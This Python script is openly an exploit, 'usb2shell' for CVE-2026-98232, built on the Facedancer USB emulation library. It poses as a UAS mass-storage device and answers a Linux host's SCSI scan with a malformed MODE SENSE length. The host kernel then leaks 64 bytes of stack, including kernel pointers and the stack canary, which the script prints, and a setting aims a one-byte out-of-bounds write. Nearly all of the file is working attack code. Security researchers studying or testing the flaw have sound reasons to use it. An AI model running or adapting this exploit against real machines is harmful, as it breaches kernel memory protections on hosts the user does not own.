#!/usr/bin/env python3
"""usb2shell (CVE-2026-98232) - malicious UAS mass-storage emulation for FD21C.

Plug the FD21C TARGET port into an unpatched Linux host.  The host scans the
new USB device, the SCSI core asks for the ATA feature page, and this device
answers MODE SENSE with a total length that makes the kernel read 64 bytes
from outside its stack buffer.  The kernel then sends those bytes back in the
MODE SELECT parameter list; we print them (hex + kernel pointers + canary).

Why UAS and not BOT: usb-storage's scsiglue.c forces
    sdev->skip_vpd_pages = !try_vpd_pages;  sdev->no_report_opcodes = 1;
so a BOT device never reaches scsi_cdl_enable().  UAS only disables REPORT
SUPPORTED OPCODES for quirk-listed VID/PIDs, so a generic UAS device works.

Run:
    python -m fd21c.runner --port COMx examples/usb2shell.py

Environment (set by the web console fields):
    FD21C_USB2SHELL_BD6      block descriptor length for MODE SENSE(6)  [55]
    FD21C_USB2SHELL_BD10     block descriptor length for MODE SENSE(10) [51]
    FD21C_USB2SHELL_OFFSET   aim the 1-byte OOB write at buf+OFFSET     [-1 = safe]

Only use this against systems you own or are explicitly authorized to test.
"""

import logging
import os
import sys

from facedancer import (DeviceSpeed, USBDirection, USBConfiguration, USBDevice,
                        USBEndpoint, USBInterface, USBTransferType, main,
                        use_inner_classes_automatically)

from usb2shell_uas import (
    COMMAND_IU_SIZE, decode_leak, is_data_in, parse_command_iu, read_ready_iu,
    response_iu, scsi_command, status_iu, write_ready_iu, xfer_len,
)

CMD_EP = 1        # OUT : UAS Command IU
STATUS_EP = 2     # IN  : Read/Write Ready IU + Response IU
DATA_IN_EP = 3    # IN  : read data
DATA_OUT_EP = 4   # OUT : write / MODE SELECT data

TAG = "[USB2SHELL]"


class UASEndpoint(USBEndpoint):
    """Endpoint that carries a UAS pipe-usage descriptor after its own.

    The pipe-usage descriptor (type 0x24) must be a *separate* descriptor:
    Linux stores descriptors following an endpoint in ep->extra, and
    uas_find_endpoints() looks for type 0x24 there.  Facedancer's default
    get_descriptor() merges extra_bytes into bLength, which would hide it.
    """

    pipe_id: int = 0

    def get_descriptor(self) -> bytes:
        descriptor = bytes([
            7,                          # bLength: endpoint descriptor only
            0x05,                       # bDescriptorType: endpoint
            self.address,
            self.attributes,
            self.max_packet_size & 0xFF,
            (self.max_packet_size >> 8) & 0xFF,
            self.interval,
            4,                          # bLength: pipe usage descriptor
            0x24,                       # bDescriptorType: pipe usage
            self.pipe_id,
            0x00,
        ])
        return descriptor


@use_inner_classes_automatically
class Usb2ShellDevice(USBDevice):
    """UAS mass-storage device that leaks the host kernel stack during scan."""

    vendor_id = 0x1209
    product_id = 0x0001
    manufacturer_string = "FD21C laboratory"
    product_string = "FD21C usb2shell (CVE-2026-98232)"
    serial_number_string = "FD21C-C46-USB2SHELL"
    device_speed = DeviceSpeed.FULL
    max_packet_size_ep0 = 64

    class Configuration(USBConfiguration):
        # TARGET only senses VBUS; the board has no remote wakeup and a 2 mA
        # budget, same as the other FD21C device scripts.
        self_powered = True
        supports_remote_wakeup = False
        max_power = 2

        class Interface(USBInterface):
            class_number = 0x08         # mass storage
            subclass_number = 0x06      # SCSI transparent
            protocol_number = 0x62      # UAS

            class Cmd(UASEndpoint):
                number = CMD_EP
                direction = USBDirection.OUT
                transfer_type = USBTransferType.BULK
                max_packet_size = 64
                pipe_id = 1

            class Status(UASEndpoint):
                number = STATUS_EP
                direction = USBDirection.IN
                transfer_type = USBTransferType.BULK
                max_packet_size = 64
                pipe_id = 2

            class DataIn(UASEndpoint):
                number = DATA_IN_EP
                direction = USBDirection.IN
                transfer_type = USBTransferType.BULK
                max_packet_size = 64
                pipe_id = 3

            class DataOut(UASEndpoint):
                number = DATA_OUT_EP
                direction = USBDirection.OUT
                transfer_type = USBTransferType.BULK
                max_packet_size = 64
                pipe_id = 4

    def __init__(self, **kwargs):
        # Facedancer resets class-level identity fields when the device is
        # instantiated, so pass them explicitly (same reason umass.py does).
        kwargs.setdefault("vendor_id", 0x1209)
        kwargs.setdefault("product_id", 0x0001)
        kwargs.setdefault("manufacturer_string", "FD21C laboratory")
        kwargs.setdefault("product_string", "FD21C usb2shell (CVE-2026-98232)")
        kwargs.setdefault("serial_number_string", "FD21C-C46-USB2SHELL")
        kwargs.setdefault("device_speed", DeviceSpeed.FULL)
        kwargs.setdefault("max_packet_size_ep0", 64)
        super().__init__(**kwargs)
        self.bd6 = int(os.environ.get("FD21C_USB2SHELL_BD6", "55"))
        self.bd10 = int(os.environ.get("FD21C_USB2SHELL_BD10", "51"))
        self.target_offset = int(os.environ.get("FD21C_USB2SHELL_OFFSET", "-1"))
        self._cmd_buffer = bytearray()
        self._busy = False
        self._pending_out = None
        self._leaks = 0
        self._commands = 0

    # ------------------------------------------------------------------
    # lifecycle
    # ------------------------------------------------------------------
    def connect(self):
        super().connect()
        print(f"{TAG} device connected: 1209:0001 UAS (protocol 0x62)", flush=True)
        print(f"{TAG} config bd6={self.bd6} bd10={self.bd10} "
              f"offset={self.target_offset}", flush=True)

    def disconnect(self):
        super().disconnect()
        print(f"{TAG} disconnected: {self._commands} commands, "
              f"{self._leaks} leaks", flush=True)

    def handle_bus_reset(self):
        self._cmd_buffer.clear()
        self._pending_out = None
        super().handle_bus_reset()

    # ------------------------------------------------------------------
    # UAS transport
    # ------------------------------------------------------------------
    def handle_data_received(self, endpoint, data):
        if endpoint.number == CMD_EP:
            self._cmd_buffer.extend(data)
            self._drain_commands()
        elif endpoint.number == DATA_OUT_EP:
            self._handle_data_out(data)
        else:
            logging.warning("usb2shell: unexpected data on endpoint %s", endpoint)

    def _drain_commands(self):
        """Process buffered Command IUs without recursing into a blocking send."""
        if self._busy:
            return
        self._busy = True
        try:
            while len(self._cmd_buffer) >= COMMAND_IU_SIZE:
                iu = bytes(self._cmd_buffer[:COMMAND_IU_SIZE])
                del self._cmd_buffer[:COMMAND_IU_SIZE]
                self._handle_command_iu(iu)
        finally:
            self._busy = False

    def _send(self, endpoint: int, data: bytes):
        if self.configuration is None:
            return
        try:
            self.send(endpoint, bytes(data), blocking=True)
        except Exception as exc:                     # host reset / timeout
            logging.warning("usb2shell: send on EP%d failed: %s", endpoint, exc)
            self._pending_out = None

    def _scsi_result(self, cdb, dlen):
        """Build the SCSI answer; fuzz bases override this to mutate it."""
        return scsi_command(cdb, dlen, self.bd6, self.bd10,
                            self.target_offset)

    def _handle_command_iu(self, iu: bytes):
        parsed = parse_command_iu(iu)
        if parsed is None:
            return
        tag, cdb = parsed
        opcode = cdb[0]
        dlen = xfer_len(cdb)
        result = self._scsi_result(cdb, dlen)
        self._commands += 1
        print(f"{TAG} cmd 0x{opcode:02x} tag={tag} xfer={dlen} "
              f"-> {result.note}", flush=True)

        if result.status != 0x00:
            self._send(STATUS_EP, status_iu(tag, result.sense))
            return

        if is_data_in(opcode):
            payload = result.data
            if dlen:
                payload = (payload + bytes(dlen))[:dlen]
                self._send(STATUS_EP, read_ready_iu(tag))
                self._send(DATA_IN_EP, payload)
            self._send(STATUS_EP, response_iu(tag))
            return

        if result.out_len:
            self._send(STATUS_EP, write_ready_iu(tag))
            self._pending_out = {
                "tag": tag,
                "need": result.out_len,
                "header": result.header_len,
                "buffer": bytearray(),
            }
            return

        self._send(STATUS_EP, response_iu(tag))

    def _handle_data_out(self, data: bytes):
        pending = self._pending_out
        if pending is None:
            logging.warning("usb2shell: data-out without a pending command")
            return
        pending["buffer"].extend(data)
        if len(pending["buffer"]) < pending["need"]:
            return

        payload = bytes(pending["buffer"][:pending["need"]])
        tag = pending["tag"]
        header = pending["header"]
        self._pending_out = None
        self._send(STATUS_EP, response_iu(tag))

        if not header:
            return
        leak = decode_leak(payload, header)
        self._report_leak(leak)

    def _report_leak(self, leak):
        self._leaks += 1
        print(f"{TAG} MODE_SELECT leak #{self._leaks}: "
              f"{len(leak.payload)} bytes (header {leak.header_len})", flush=True)
        print(f"{TAG} LEAK64 {leak.payload.hex()}", flush=True)
        for offset, value in leak.addresses:
            print(f"{TAG} PTR {offset} 0x{value:016x}", flush=True)
        for offset, value in leak.canaries:
            print(f"{TAG} CANARY {offset} 0x{value:016x}", flush=True)
        for row in range(0, len(leak.payload), 16):
            chunk = leak.payload[row:row + 16]
            text = "".join(chr(b) if 0x20 <= b < 0x7F else "." for b in chunk)
            print(f"{TAG} HEX {row:04x} {chunk.hex(' ')} |{text}|", flush=True)
        print(f"{TAG} LEAK_DONE", flush=True)


def _main():
    level = os.environ.get("FD21C_LOG_LEVEL", "INFO").upper()
    logging.basicConfig(level=getattr(logging, level, logging.INFO))
    device = Usb2ShellDevice()

    async def announce():
        logging.info("usb2shell: waiting for the host to connect")
        await device.wait_for_host()
        print(f"{TAG} host configured the device; waiting for the SCSI scan",
              flush=True)

    main(device, announce())


if __name__ == "__main__":
    _main()
